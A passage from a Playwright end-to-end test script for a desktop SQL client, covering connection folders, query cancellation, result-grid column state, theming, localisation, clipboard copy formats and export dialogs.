      if (tries === 20) throw new Error(`"${name}" is not under its own box: ${JSON.stringify(from)} is over ${JSON.stringify(await pressedRow(from))}`);
      from = await settledBox(row.locator(".label"));
    }
    await page.mouse.move(from.x + from.width / 2, from.y + from.height / 2);
    await page.mouse.down();
    await page.mouse.move(from.x + from.width / 2, from.y + from.height / 2 + 12, { steps: 3 });
    // The row pressed is the one dragged; another row dragged is a failure now, not in 30 s.
    const dragged = page.locator(".connection-row.dragged");
    await dragged.waitFor();
    const draggedName = await dragged.textContent();
    assert.ok(draggedName.includes(name), `pressed on "${name}" but "${draggedName}" is dragged`);
    for (let attempt = 0; ; attempt++) {
      const to = await settledBox(target());
      await page.mouse.move(to.x + to.width / 2 + (attempt % 2), to.y + to.height / 2, { steps: attempt === 0 ? 8 : 2 });
      try {
        await target().and(page.locator(".drop-target")).waitFor({ timeout: 3_000 });
        return;
      } catch (error) {
        if (attempt < 4) continue;
        // What the pointer is over, and whether the drag is still on, for the next failure.
        const state = await page.evaluate(({ x, y }) => ({
          under: document.elementFromPoint(x, y)?.outerHTML.slice(0, 200) ?? null,
          dragging: document.querySelector(".connection-row.dragged")?.textContent ?? null,
        }), { x: to.x + to.width / 2, y: to.y + to.height / 2 });
        throw new Error(`${error.message}\n${JSON.stringify(state)}`);
      }
    }
  }
  const dockerTitle = () => page.locator('.connection-folder-row[data-drop-folder="docker"][data-drop-personal="false"]');
  await dragConnection("Shop (SQLite)", dockerTitle);
  await shot("sdb-13-dragging");
  await page.mouse.up();
  await page.waitForFunction(() =>
    [...document.querySelectorAll(".connection-folder-row")].some(
      (row) => row.querySelector(".label")?.textContent === "docker" && row.parentElement?.textContent?.includes("Shop (SQLite)"),
    ),
  );
  assert.ok(existsSync(movedShop) && !existsSync(shopFile), "the file moved into docker/");
  assert.equal(readFileSync(movedShop, "utf8"), shopBefore, "byte for byte");
  await shot("sdb-13-dropped");
  // It keeps working, and is still trusted: the explorer connects with no review of a change.
  await page.getByRole("button", { name: "Expand or collapse Shop (SQLite)", exact: true }).click();
  await page.getByRole("button", { name: "Expand or collapse schema main", exact: true }).waitFor();
  assert.equal(await page.getByRole("dialog", { name: "This changed since you trusted the repository" }).count(), 0);
  // Folding keeps the explorer session and its loaded schemas mounted. Searching temporarily
  // reveals matches and closing the search restores the folded state.
  const dockerFolder = page.getByRole("button", { name: "Expand or collapse docker", exact: true });
  await dockerFolder.focus();
  await page.keyboard.press("Space");
  assert.equal(await dockerFolder.getAttribute("aria-expanded"), "false");
  await page.locator('.connection-row:has-text("Shop (SQLite)")').waitFor({ state: "hidden" });
  await page.keyboard.press("Control+Shift+F");
  const foldedFilter = page.getByRole("searchbox", { name: "Filter the explorer" });
  await foldedFilter.fill("Shop (SQLite)");
  await page.locator('.connection-row:has-text("Shop (SQLite)")').waitFor({ state: "visible" });
  await foldedFilter.fill("");
  await page.keyboard.press("Escape");
  await page.locator('.connection-row:has-text("Shop (SQLite)")').waitFor({ state: "hidden" });
  await dockerFolder.focus();
  await page.keyboard.press("Enter");
  await page.getByRole("button", { name: "Expand or collapse schema main", exact: true }).waitFor({ state: "visible" });
  // Into a new nested folder from the dialog; the explorer's own session closes for the move.
  await (await connectionMenu("Shop (SQLite)")).getByRole("menuitem", { name: "Move to folder…" }).click();
  const moveDialog = page.getByRole("dialog", { name: "Move Shop (SQLite) to a folder" });
  await moveDialog.getByLabel("Folder", { exact: true }).fill("docker/eu");
  await shot("sdb-13-move-dialog");
  await moveDialog.getByRole("button", { name: "Move", exact: true }).click();
  await moveDialog.waitFor({ state: "detached" });
  await page.locator('.connection-folder-row[data-drop-folder="docker/eu"]').waitFor();
  assert.ok(existsSync(nestedShop) && !existsSync(movedShop));
  // It stays mounted while its parent is hidden, so inspect it even when it is not accessible.
  const euFolder = page.locator('button[aria-label="Expand or collapse eu"]');
  // Collapse all affects nested connection folders only; the live explorer stays mounted.
  await page.getByRole("button", { name: "Expand or collapse Shop (SQLite)", exact: true }).click();
  const nestedSchema = page.getByRole("button", { name: "Expand or collapse schema main", exact: true });
  await nestedSchema.waitFor();
  const collapseFolders = page.getByRole("button", { name: "Collapse all connection folders" });
  await collapseFolders.focus();
  await page.keyboard.press("Enter");
  assert.equal(await dockerFolder.getAttribute("aria-expanded"), "false");
  assert.equal(await euFolder.getAttribute("aria-expanded"), "false");
  await nestedSchema.waitFor({ state: "hidden" });
  // Searching temporarily opens ancestors, then clearing restores the collapsed state.
  await page.keyboard.press("Control+Shift+F");
  const collapseFilter = page.getByRole("searchbox", { name: "Filter the explorer" });
  await collapseFilter.fill("Shop (SQLite)");
  await nestedSchema.waitFor({ state: "visible" });
  await collapseFilter.fill("");
  await page.keyboard.press("Escape");
  assert.equal(await dockerFolder.getAttribute("aria-expanded"), "false");
  await dockerFolder.click();
  assert.equal(await euFolder.getAttribute("aria-expanded"), "false");
  await euFolder.click();
  await nestedSchema.waitFor({ state: "visible" });
  await euFolder.click();
  await page.locator('.connection-row:has-text("Shop (SQLite)")').waitFor({ state: "hidden" });
  await dockerFolder.click();
  await euFolder.waitFor({ state: "hidden" });
  await dockerFolder.click();
  assert.equal(await euFolder.getAttribute("aria-expanded"), "false", "the child keeps its own folded state");
  await euFolder.click();
  // Back to no folder by dragging it onto "No folder"; the empty folders go.
  await dragConnection("Shop (SQLite)", () => page.locator('.drop-zone[data-drop-folder=""]'));
  await page.mouse.up();
  await page.locator('.connection-folder-row[data-drop-folder="docker/eu"]').waitFor({ state: "detached" });
  assert.ok(existsSync(shopFile) && !existsSync(join(demo, ".spelaion", "connections", "docker", "eu")));
  assert.equal(readFileSync(shopFile, "utf8"), shopBefore);

  step("SQLite: aggregation");
  panel = await newQuery(
    "Shop (SQLite)",
    "select c.country, count(*) as orders, round(sum(o.total), 2) as total\nfrom orders o\njoin customer c on c.id = o.customer_id\ngroup by c.country\norder by total desc;",
  );
  const editorDivider = panel.getByRole("separator", { name: "Resize editor and results" });
  assert.equal(await editorDivider.getAttribute("aria-valuenow"), "42");
  await editorDivider.focus();
  await page.keyboard.press("ArrowDown");
  assert.equal(await editorDivider.getAttribute("aria-valuenow"), "44");
  await page.keyboard.press("Home");
  assert.equal(await editorDivider.getAttribute("aria-valuenow"), "12");
  await page.keyboard.press("End");
  assert.equal(await editorDivider.getAttribute("aria-valuenow"), "85");
  await editorDivider.dblclick();
  assert.equal(await editorDivider.getAttribute("aria-valuenow"), "42");
  await run(panel);
  await panel.locator(ROWS, { hasText: "6 rows" }).waitFor();
  // The pictures the docs site shows (SDB-691): named, taken in the demo repository's Shop
  // connection and nothing else, in both themes, and listed in docs-shots/manifest.json with the
  // window's size. On a tag, smoke-windows.yml runs it (with the rest, up to the cut), checks the
  // size and attaches the folder to the release as assets (CONTRIBUTING.md names them). They leave
  // nothing behind: the aggregation tab stays as it was and the theme goes back.
  // Needs (e2e/steps.mjs): the aggregation tab the step before opened.
  step("docs screenshots: the editor with its result, in both themes", { needs: ["SQLite: aggregation"] });
  {
    const docsShots = join(shots, "docs-shots");
    mkdirSync(docsShots, { recursive: true });
    const taken = [];
    for (const theme of ["light", "dark"]) {
      const putBack = await lookOf(theme);
      await settled();
      const name = `query-results-${theme}`;
      await page.screenshot({ path: join(docsShots, `${name}.png`) });
      taken.push({ name: `${name}.png`, theme, ...(await page.evaluate(() => ({ width: innerWidth, height: innerHeight }))) });
      await putBack();
    }
    writeFileSync(join(docsShots, "manifest.json"), `${JSON.stringify({ shots: taken }, null, 2)}\n`);
    // Nothing on a picture may name a person or a real host: the page's text is the demo's.
    const text = await page.evaluate(() => document.body.innerText);
    for (const own of [userInfo().username, hostname()]) {
      assert.ok(own.length < 4 || !text.toLowerCase().includes(own.toLowerCase()), `the page shows "${own}", which does not belong on a documentation picture`);
    }
  }
  step("results: elapsed time, cancellation and toolbar Refresh (SDB-430)");
  // Its runs stay out of the history, which the history step counts.
  await setHistorySaving("Shop (SQLite)", false);
  {
    const tabStrip = page.locator(".tabbar");
    const previousTab = await tabStrip.locator(".tab.active").elementHandle();
    const busy = await newQuery("Shop (SQLite)", "with recursive spin(i) as (values(1) union all select i + 1 from spin) select count(*) from spin;");
    const runningTab = await tabStrip.locator(".tab.active").elementHandle();
    const progress = busy.locator(".result-run-progress");
    const timer = progress.getByRole("timer");
    const cancel = progress.getByRole("button", { name: "Cancel query", exact: true });
    await run(busy);
    await progress.getByText("Running query…", { exact: true }).waitFor();
    assert.equal(await busy.locator(".grid-host").count(), 0);
    const firstTick = await timer.textContent();
    assert.match(firstTick, /^\d+\.\d s$/);
    await page.waitForFunction(
      ([el, first]) => el.textContent !== first,
      [await timer.elementHandle(), firstTick],
    );
    await previousTab.click();
    assert.equal(await progress.count(), 0);
    await runningTab.click();
    assert.notEqual(await timer.textContent(), firstTick);
    await busy.getByRole("button", { name: "Maximize results (Ctrl+Alt+M)" }).click();
    await busy.locator(".editor-pane").waitFor({ state: "hidden" });
    const spinner = await progress.locator(".result-run-spinner").elementHandle();
    await page.waitForFunction((el) => getComputedStyle(el).opacity === "1", spinner);
    await shot("sdb-430-query-progress");
    await cancel.click();
    await progress.waitFor({ state: "detached" });
    await busy.locator(".messages").getByText("Statement 1: Query cancelled", { exact: true }).waitFor();
    await busy.getByRole("button", { name: "Restore the editor (Ctrl+Alt+M)" }).click();

    // Send several batches, then block on the last row so cancellation can be tested during streaming.
    await replaceQuery(busy, `with recursive
      rows(i) as (values(1) union all select i + 1 from rows where i < 100000),
      spin(n) as (values(1) union all select n + 1 from spin)
      select i, case when i = 100000 then (select count(*) from spin) else i end as value from rows;`);
    await run(busy);
    await busy.locator('.grid-scroller[aria-label^="Result with "]:not([aria-label="Result with 0 rows"])').waitFor();
    await busy.locator(".result-tab-list").getByRole("button", { name: /^Messages/ }).click();
    await cancel.click();
    await progress.waitFor({ state: "detached" });
    await busy.locator(".result-tab-list").getByRole("button", { name: /^Messages/ }).click();
    await busy.locator(".messages").getByText("Statement 1: Query cancelled", { exact: true }).waitFor();

    await replaceQuery(busy, "select id, name from customer order by id limit 1;");
    await run(busy);
    await busy.locator(ROWS, { hasText: /^1 row$/ }).waitFor();
    assert.equal(await progress.count(), 0);
    const refresh = busy.locator(".result-tools").getByRole("button", { name: "Refresh", exact: true });
    assert.equal(await busy.getByRole("button", { name: "Refresh", exact: true }).count(), 1);
    assert.ok(await refresh.evaluate((button) => button.compareDocumentPosition(button.closest(".result-tools").querySelector("input")) & Node.DOCUMENT_POSITION_FOLLOWING));
    const before = await busy.locator(".result-tab-item.active").getAttribute("data-result");
    await busy.getByRole("button", { name: "Add row", exact: true }).click();
    await page.getByRole("dialog", { name: "New row" }).getByRole("button", { name: "Add", exact: true }).click();
    await busy.getByRole("button", { name: "Discard new row 1" }).waitFor();
    await refresh.click();
    await busy.getByText("Apply or discard the pending changes first", { exact: true }).waitFor();
    assert.equal(await busy.locator(".result-tab-item.active").getAttribute("data-result"), before);
    await busy.getByRole("button", { name: "Discard new row 1" }).click();
    await busy.getByText("No pending changes", { exact: true }).waitFor();
    await refresh.focus();
    await page.keyboard.press("Enter");
    await page.waitForFunction((old) => {
      const active = document.querySelector(".tab-panel:not([hidden]) .result-tab-item.active");
      return active !== null && active.getAttribute("data-result") !== old;
    }, before);
    await busy.locator(ROWS, { hasText: /^1 row$/ }).waitFor();
    await page.keyboard.press("Control+w");
  }
  await setHistorySaving("Shop (SQLite)", true);
  step("columns: a width set by hand stays when the same columns come back, and other columns start at their own (SDB-649)");
  // Its runs stay out of the history, which the history step counts.
  await setHistorySaving("Shop (SQLite)", false);
  {
    const kept = await newQuery("Shop (SQLite)", "select id, name from customer order by id limit 1;");
    await run(kept);
    await kept.locator(ROWS, { hasText: /^1 row$/ }).waitFor();
    const keptGrid = kept.locator(".grid-scroller");
    const widthsOf = async () => (await keptGrid.getAttribute("data-column-widths")).split(",").map(Number);
    // The next result of the tab, shown: the row count alone is the same before and after.
    const nextResult = async (action) => {
      const before = await kept.locator(".result-tab-item.active").getAttribute("data-result");
      await action();
      await page.waitForFunction((old) => {
        const active = document.querySelector(".tab-panel:not([hidden]) .result-tab-item.active");
        return active !== null && active.getAttribute("data-result") !== old;
      }, before);
      await kept.locator(ROWS, { hasText: /^1 row$/ }).waitFor();
    };
    const [idWidth, nameWidth] = await widthsOf();
    const keptBox = await keptGrid.boundingBox();
    // Row numbers take 52 px while the result has under 10,000 rows.
    const idEdge = keptBox.x + 52 + idWidth;
    await page.mouse.move(idEdge - 1, keptBox.y + 18);
    await page.mouse.down();
    await page.mouse.move(idEdge + 60, keptBox.y + 18, { steps: 5 });
    await page.mouse.up();
    assert.deepEqual(await widthsOf(), [idWidth + 61, nameWidth]);
    await nextResult(() => kept.locator(".result-tools").getByRole("button", { name: "Refresh", exact: true }).click());
    assert.deepEqual(await widthsOf(), [idWidth + 61, nameWidth], "Refresh keeps the width set by hand");
    await nextResult(() => run(kept));
    assert.deepEqual(await widthsOf(), [idWidth + 61, nameWidth], "running the query again keeps the width set by hand");
    // Other columns: each one at its automatic width, as in the first result.
    await replaceQuery(kept, "select name, id from customer order by id limit 1;");
    await nextResult(() => run(kept));
    assert.deepEqual(await widthsOf(), [nameWidth, idWidth], "another set of columns starts at the automatic widths");
    // And the first columns, back in the tab, take the width set on them.
    await replaceQuery(kept, "select id, name from customer order by id limit 1;");
    await nextResult(() => run(kept));
    assert.deepEqual(await widthsOf(), [idWidth + 61, nameWidth], "the same columns again take the width set by hand");
    await page.keyboard.press("Control+w");
  }
  await setHistorySaving("Shop (SQLite)", true);
  step("columns: a hidden column and the frozen first column stay when the same columns come back, also after a failed run (SDB-650)");
  // Its runs stay out of the history, which the history step counts.
  await setHistorySaving("Shop (SQLite)", false);
  {
    const kept = await newQuery("Shop (SQLite)", "select id, name from customer order by id limit 1;");
    await run(kept);
    await kept.locator(ROWS, { hasText: /^1 row$/ }).waitFor();
    const keptGrid = kept.locator(".grid-scroller");
    const widthsOf = async () => (await keptGrid.getAttribute("data-column-widths")).split(",").map(Number);
    const keptMenu = kept.locator(".result-grid-menu");
    const nextResult = async (action) => {
      // After a failed run no result is active: no id to compare with.
      const before = await kept.locator(".result-tab-item.active").first().getAttribute("data-result", { timeout: 1000 }).catch(() => null);
      await action();
      await page.waitForFunction((old) => {
        const active = document.querySelector(".tab-panel:not([hidden]) .result-tab-item.active");
        return active !== null && active.getAttribute("data-result") !== old;
      }, before);
      await kept.locator(ROWS, { hasText: /^1 row$/ }).waitFor();
    };
    const [idWidth] = await widthsOf();
    const box = await keptGrid.boundingBox();
    // Row numbers take 52 px while the result has under 10,000 rows.
    const idHeader = { x: box.x + 52 + 10, y: box.y + 18 };
    const nameHeader = { x: box.x + 52 + idWidth + 10, y: box.y + 18 };
    const frozenNow = async () => {
      await page.mouse.click(idHeader.x, idHeader.y, { button: "right" });
      const frozen = await keptMenu.getByRole("menuitemcheckbox", { name: "Freeze first column" }).getAttribute("aria-checked");
      await page.keyboard.press("Escape");
      await keptMenu.waitFor({ state: "detached" });
      return frozen === "true";
    };
    await page.mouse.click(idHeader.x, idHeader.y, { button: "right" });
    await keptMenu.getByRole("menuitemcheckbox", { name: "Freeze first column" }).click();
    await page.mouse.click(nameHeader.x, nameHeader.y, { button: "right" });
    await keptMenu.getByRole("menuitem", { name: "Hide name" }).click();
    assert.equal((await widthsOf())[1], 0, "name is hidden");
    assert.equal(await frozenNow(), true, "the first column is frozen");
    await nextResult(() => kept.locator(".result-tools").getByRole("button", { name: "Refresh", exact: true }).click());
    assert.equal((await widthsOf())[1], 0, "Refresh keeps the hidden column");
    await nextResult(() => run(kept));
    assert.equal((await widthsOf())[1], 0, "running the query again keeps the hidden column");
    assert.equal(await frozenNow(), true, "running the query again keeps the frozen column");
    // A run that fails leaves the tab with no result, so the grid unmounts.
    await replaceQuery(kept, "select id, name from no_such_table_650;");
    await run(kept);
    await kept.locator(".grid-scroller").waitFor({ state: "detached" });
    await replaceQuery(kept, "select id, name from customer order by id limit 1;");
    await nextResult(() => run(kept));
    assert.equal((await widthsOf())[1], 0, "the hidden column survives a failed run");
    assert.equal(await frozenNow(), true, "the frozen column survives a failed run");
    // Other columns start with everything shown.
    await replaceQuery(kept, "select name, id from customer order by id limit 1;");
    await nextResult(() => run(kept));
    assert.ok((await widthsOf()).every((w) => w > 0), "another set of columns shows every column");
    assert.equal(await frozenNow(), false, "another set of columns starts unfrozen");
    await page.keyboard.press("Control+w");
  }
  await setHistorySaving("Shop (SQLite)", true);
  // Needs (e2e/steps.mjs): on the aggregation tab the step before opened.
  step("SQL syntax remains legible when switching themes", { needs: ["SQLite: aggregation"] });
  const originalSql = await panel.locator(".cm-content").innerText();
  await replaceQuery(panel, "SELECT 'soft red', 42 AS n;");
  const keywords = panel.locator(".cm-content .sql-keyword");
  const strings = panel.locator(".cm-content .sql-string");
  const numbers = panel.locator(".cm-content .sql-literal");
  await keywords.first().waitFor();
  await strings.first().waitFor();
  await numbers.first().waitFor();
  const lightKeywordColor = await keywords.first().evaluate((el) => getComputedStyle(el).color);
  const lightStringColor = await strings.first().evaluate((el) => getComputedStyle(el).color);
  const lightNumberColor = await numbers.first().evaluate((el) => getComputedStyle(el).color);
  assert.equal(lightKeywordColor, "rgb(119, 0, 136)");
  await setTheme("dark", "dark");
  assert.equal(await keywords.first().evaluate((el) => getComputedStyle(el).color), "rgb(199, 146, 234)");
  assert.equal(await strings.first().evaluate((el) => getComputedStyle(el).color), "rgb(230, 161, 155)");
  assert.equal(await numbers.first().evaluate((el) => getComputedStyle(el).color), "rgb(131, 201, 149)");
  await shot("03-grid-dark");
  await setTheme("light", "light");
  assert.equal(await keywords.first().evaluate((el) => getComputedStyle(el).color), lightKeywordColor);
  assert.equal(await strings.first().evaluate((el) => getComputedStyle(el).color), lightStringColor);
  assert.equal(await numbers.first().evaluate((el) => getComputedStyle(el).color), lightNumberColor);
  await replaceQuery(panel, originalSql);
  await panel.locator(".cm-content").click();
  await page.keyboard.press("Control+f");
  const searchInput = panel.locator('.cm-search input[name="search"]');
  await searchInput.fill("country");
  await setLanguage("es");
  assert.equal(await searchInput.inputValue(), "country");
  assert.equal(await searchInput.getAttribute("aria-label"), "Buscar");
  await panel.locator('.cm-search button[name="next"]', { hasText: "siguiente" }).waitFor();
  await panel.getByRole("textbox", { name: "Editor SQL" }).waitFor();
  await panel.locator(ROWS, { hasText: "6 filas" }).waitFor();
  // The tab's label in Spanish; its number depends on the tabs earlier steps opened (the
  // SDB-502 step opens one to read its connection picker).
  await page.getByRole("tab", { name: /Consulta \d+/ }).waitFor();
  await shot("03-espanol");
  await setLanguage("en");
  await panel.locator('.cm-search button[name="close"]').click();
  await panel.locator(".cm-content").click();
  await page.keyboard.press("Control+Alt+g");
  const gotoInput = panel.locator('.cm-goto-line input[name="line"]');
  await gotoInput.fill("3");
  await setLanguage("es");
  await panel.locator(".cm-goto-line label", { hasText: "Ir a la línea" }).waitFor();
  assert.equal(await gotoInput.inputValue(), "3");
  await setLanguage("en");
  await panel.locator(".cm-goto-line .cm-dialog-close").click();
  await shot("03-sqlite");

  // Needs (e2e/steps.mjs): copies the aggregation result.
  step("copy: selection as TSV, with headers and as JSON (formatted by the core)", { needs: ["SQLite: aggregation"] });
  // Capture what goes to the clipboard instead of touching the system one. `shared:` keeps it
  // when this step is left out of a step selection (e2e/steps.mjs): later copies read it.
  shared: await page.evaluate(() => {
    window.__copied = [];
    navigator.clipboard.writeText = (text) => {
      window.__copied.push(text);
      return Promise.resolve();
    };
    // HTML copies go through write(): what is kept is the HTML.
    navigator.clipboard.write = async (items) => {
      window.__copied.push(await (await items[0].getType("text/html")).text());
    };
  });
  // What the captured clipboard holds, for a failure to say: how many copies, the last ones, and
  // whether the capture is still in place (a page that reloaded would have the system's again).
  const clipboardState = () =>
    page.evaluate(() => ({
      captured: Array.isArray(window.__copied),
      copies: window.__copied?.length ?? null,
      last: (window.__copied ?? []).slice(-3),
      writeTextCaptured: String(navigator.clipboard.writeText).includes("__copied"),
    }));
  // The `count`th copy since the capture began: waited for, then checked to be the last one, so
  // a copy that never comes, or one too many, fails at once and says what the clipboard held.
  const copied = async (count) => {
    try {
      await page.waitForFunction((n) => (window.__copied?.length ?? 0) >= n, count);
    } catch {
      throw new Error(`copy ${count} never reached the clipboard: ${JSON.stringify(await clipboardState())}`);
    }
    const state = await clipboardState();
    assert.equal(state.copies, count, `copy ${count} expected; the clipboard holds ${JSON.stringify(state)}`);
    return page.evaluate(() => window.__copied[window.__copied.length - 1]);
  };
  // The grid is a canvas: what it draws is read back as pixels (CSS coordinates).
  const pixel = (target, x, y) =>
    target.locator(".grid-canvas").evaluate((canvas, [x, y]) => {
      const dpr = window.devicePixelRatio || 1;
      const d = canvas.getContext("2d").getImageData(Math.round(x * dpr), Math.round(y * dpr), 1, 1).data;
      return `${d[0]},${d[1]},${d[2]}`;
    }, [x, y]);
  // Pixels of a rectangle that differ clearly from its top-left one (text, a checkbox…).
  const inked = (target, x0, y0, x1, y1) =>
    target.locator(".grid-canvas").evaluate((canvas, [x0, y0, x1, y1]) => {
      const dpr = window.devicePixelRatio || 1;
      const ctx = canvas.getContext("2d");
      const d = ctx.getImageData(Math.round(x0 * dpr), Math.round(y0 * dpr), Math.round((x1 - x0) * dpr), Math.round((y1 - y0) * dpr)).data;
      let count = 0;
      for (let i = 0; i < d.length; i += 4) {
        if (Math.abs(d[i] - d[0]) + Math.abs(d[i + 1] - d[1]) + Math.abs(d[i + 2] - d[2]) > 60) count++;
      }
      return count;
    }, [x0, y0, x1, y1]);
  // The longest time between two painted frames while `action` runs: the UI must not freeze.
  async function longestFrameGap(action) {
    await page.evaluate(() => {
      window.__gaps = [];
      window.__gapsOn = true;
      let last = performance.now();
      const tick = (now) => {
        window.__gaps.push(now - last);
        last = now;
        if (window.__gapsOn) requestAnimationFrame(tick);
      };
      requestAnimationFrame(tick);
    });
    const started = Date.now();
    await action();
    const elapsed = Date.now() - started;
    const gap = await page.evaluate(() => {
      window.__gapsOn = false;
      return Math.round(Math.max(0, ...window.__gaps));
    });
    return { elapsed, gap };
  }
  async function setGridLook(look) {
    await withSettings("appearance", async (settings) => {
      for (const [name, on] of Object.entries(look)) {
        const box = settings.locator(`input[name="${name}"]`);
        if ((await box.isChecked()) !== on) await box.click();
        await page.waitForFunction(([n, v]) => {
          const input = document.querySelector(`input[name="${n}"]`);
          return input?.checked === v && !input.matches(":disabled");
        }, [name, on]);
      }
    });
  }
  const grid = panel.locator(".grid-scroller");
  const gridBox = await grid.boundingBox();
  // First data cell: below the 34 px header, right of the row numbers.
  await page.mouse.click(gridBox.x + 80, gridBox.y + 34 + 12);
  await panel.getByRole("button", { name: "Select all cells", exact: true }).click();
  await page.keyboard.press("Control+c");
  const all = (await copied(1)).trimEnd().split("\n");
  assert.equal(all.length, 6);
  assert.equal(all[0].split("\t").length, 3);
  await page.mouse.click(gridBox.x + 80, gridBox.y + 34 + 12);
  await page.keyboard.press("Shift+ArrowDown");
  await page.keyboard.press("Shift+ArrowDown");
  await page.keyboard.press("Shift+ArrowRight");
  await page.keyboard.press("Control+Shift+c");
  const withHeaders = (await copied(2)).trimEnd().split("\n");
  assert.deepEqual(withHeaders[0].split("\t"), ["country", "orders"]);
  assert.equal(withHeaders.length, 4);
  await page.mouse.click(gridBox.x + 80, gridBox.y + 34 + 12, { button: "right" });
  await panel.getByRole("menuitem", { name: "Copy ▸" }).hover();
  await panel.getByRole("menuitem", { name: "Copy as JSON" }).waitFor();
  await shot("03b-copy-menu");
  await panel.getByRole("menuitem", { name: "Copy as JSON" }).click();
  const json = JSON.parse(await copied(3));
  assert.equal(json.length, 3);
  assert.equal(typeof json[0].orders, "number");
  assert.ok(json[0].country);
  await panel.getByRole("status").filter({ hasText: "Copied 3 rows × 2 columns" }).waitFor();
  await page.mouse.click(gridBox.x + 80, gridBox.y + 34 + 12);
  await page.mouse.click(gridBox.x + 80, gridBox.y + 34 + 12, { button: "right" });
  await panel.getByRole("menuitem", { name: "Copy ▸" }).hover();
  await panel.getByRole("menuitem", { name: "Copy as Markdown table" }).click();
  const markdown = (await copied(4)).trimEnd().split("\n");
  assert.equal(markdown[0], "| country |");
  assert.equal(markdown[1], "| --- |");
  assert.equal(markdown.length, 3);
  await panel.getByRole("status").filter({ hasText: "Copied 1 row × 1 column" }).waitFor();
  await page.mouse.click(gridBox.x + 80, gridBox.y + 34 + 12);
  await page.keyboard.press("Shift+ArrowDown");
  await page.keyboard.press("Shift+ArrowDown");
  await page.mouse.click(gridBox.x + 80, gridBox.y + 34 + 12, { button: "right" });
  await panel.getByRole("menuitem", { name: "Copy ▸" }).hover();
  await panel.getByRole("menuitem", { name: "Copy as SQL IN list" }).click();
  assert.match(await copied(5), /^\('[^']+', '[^']+', '[^']+'\)$/);
  await page.mouse.click(gridBox.x + 80, gridBox.y + 34 + 12, { button: "right" });
  await panel.getByRole("menuitem", { name: "Copy ▸" }).hover();
  await panel.getByRole("menuitem", { name: "Copy as SQL INSERT" }).click();
  const tuples = json.map((row) => `('${row.country.replaceAll("'", "''")}')`).join(",\n  ");
  assert.equal(await copied(6), `INSERT INTO table_name (country) VALUES ${tuples};\n`);
  {
    // The same copy from the command palette, on the selection still there (SDB-441).
    await page.keyboard.press("Control+Shift+P");
    const commandPalette = page.getByRole("dialog", { name: "Command palette" });
    await commandPalette.getByRole("combobox").fill("selected cells as an in list");
    const first = commandPalette.getByRole("listbox", { name: "Commands and objects" }).getByRole("option").first();
    assert.equal(await first.locator(".palette-label").innerText(), "Table data: Copy the selected cells as an IN list");
    await page.keyboard.press("Enter");
    await commandPalette.waitFor({ state: "detached" });
    assert.match(await copied(7), /^\('[^']+', '[^']+', '[^']+'\)$/);
  }

  // Needs (e2e/steps.mjs): reads the copy step's grid box.
  step("copy special: a custom delimiter, quote, row delimiter and row numbers, kept as the copy defaults (SDB-388)", { needs: ["copy: selection as TSV"] });
  {
    const openCopySpecial = async () => {
      await page.mouse.click(gridBox.x + 80, gridBox.y + 34 + 12);
      await page.keyboard.press("Shift+ArrowDown");
      await page.keyboard.press("Shift+ArrowRight");
      await page.mouse.click(gridBox.x + 80, gridBox.y + 34 + 12, { button: "right" });
      await panel.getByRole("menuitem", { name: "Copy ▸" }).hover();
      await panel.getByRole("menuitem", { name: "Copy special…" }).click();
      const dialog = page.getByRole("dialog", { name: "Copy special" });
      await dialog.waitFor();
      // The options arrive from the core's copy defaults.
      await dialog.getByRole("combobox", { name: "Delimiter", exact: true }).waitFor();
      return dialog;
    };
    let dialog = await openCopySpecial();
    await dialog.getByRole("combobox", { name: "Delimiter", exact: true }).selectOption("other");
    await dialog.getByRole("textbox", { name: "Character", exact: true }).fill("~");
    await dialog.getByRole("combobox", { name: "Quote character", exact: true }).selectOption("'");
    await dialog.getByRole("combobox", { name: "Row delimiter", exact: true }).selectOption("crLf");
    await dialog.getByRole("textbox", { name: "NULL as", exact: true }).fill("NULL");
    await dialog.getByRole("checkbox", { name: "Row numbers", exact: true }).check();
    await shot("03b2-copy-special-light");
    await darkShot("03b2-copy-special-dark");
    await dialog.getByRole("button", { name: "Copy", exact: true }).click();
    await dialog.waitFor({ state: "detached" });
    const lines = (await copied(8)).split("\r\n");
    assert.deepEqual(lines[0].split("~"), ["#", "country", "orders"]);
    assert.equal(lines.length, 4, lines.join("|"));
    assert.equal(lines[1].split("~")[0], "1");
    assert.equal(lines[2].split("~")[0], "2");
    assert.equal(lines[3], "");
    await panel.getByRole("status").filter({ hasText: "Copied 2 rows × 2 columns" }).waitFor();
    // The choices are the copy defaults: the dialog opens with them. Options that could not be
    // read back (the delimiter is the quote) are refused by the core, inside the dialog.
    dialog = await openCopySpecial();
    assert.equal(await dialog.getByRole("textbox", { name: "Character", exact: true }).inputValue(), "~");
    assert.equal(await dialog.getByRole("combobox", { name: "Row delimiter", exact: true }).inputValue(), "crLf");
    assert.ok(await dialog.getByRole("checkbox", { name: "Row numbers", exact: true }).isChecked());
    await dialog.getByRole("textbox", { name: "Character", exact: true }).fill("'");
    await dialog.getByRole("button", { name: "Copy", exact: true }).click();
    await dialog.getByRole("alert").filter({ hasText: "the delimiter and the quote must be different characters" }).waitFor();
    await dialog.getByRole("button", { name: "Cancel" }).click();
    await dialog.waitFor({ state: "detached" });
    // Copy as SQL UPDATE: a join is refused with its reason, nothing is copied.
    await page.mouse.click(gridBox.x + 80, gridBox.y + 34 + 12, { button: "right" });
    await panel.getByRole("menuitem", { name: "Copy ▸" }).hover();
    await panel.getByRole("menuitem", { name: "Copy as SQL UPDATE" }).click();
    await panel.getByRole("status").filter({ hasText: "Could not copy as UPDATE: the result is not a plain SELECT of one table" }).waitFor();
    assert.equal(await page.evaluate(() => window.__copied.length), 8);
  }

  // Needs (e2e/steps.mjs): exports the aggregation result.
  step("export: the loaded result, every row run again with CSV options, and a selection", { needs: ["SQLite: aggregation"] });
  // The native save dialog cannot be driven: src/dialogs.ts takes this path instead.
  const exportPath = (name) => join(userDir, name);
  const answerSaveDialog = (path) => page.evaluate((target) => (window.__spelaionSavePath = target), path);
  /** Opens the export dialog from `open`, picks the format, lets `setup` change the rest,
   *  exports to `path` and returns the dialog's last message. */
  const exportWith = async (open, title, format, path, setup) => {
    await answerSaveDialog(path);
    await open();
    const dialog = page.getByRole("dialog", { name: title });
    await dialog.waitFor();
    await chooseExportFormat(dialog, format);
    if (setup) await setup(dialog);
    await dialog.getByRole("button", { name: "Export…" }).click();
    const message = dialog.locator(".export-result");
    await message.waitFor();
    const text = await message.innerText();
    await shot(`03c-export-${format}`);
    await dialog.getByRole("button", { name: "Close", exact: true }).click();
    await dialog.waitFor({ state: "detached" });
    await page.evaluate(() => delete window.__spelaionSavePath);
    return text;
  };
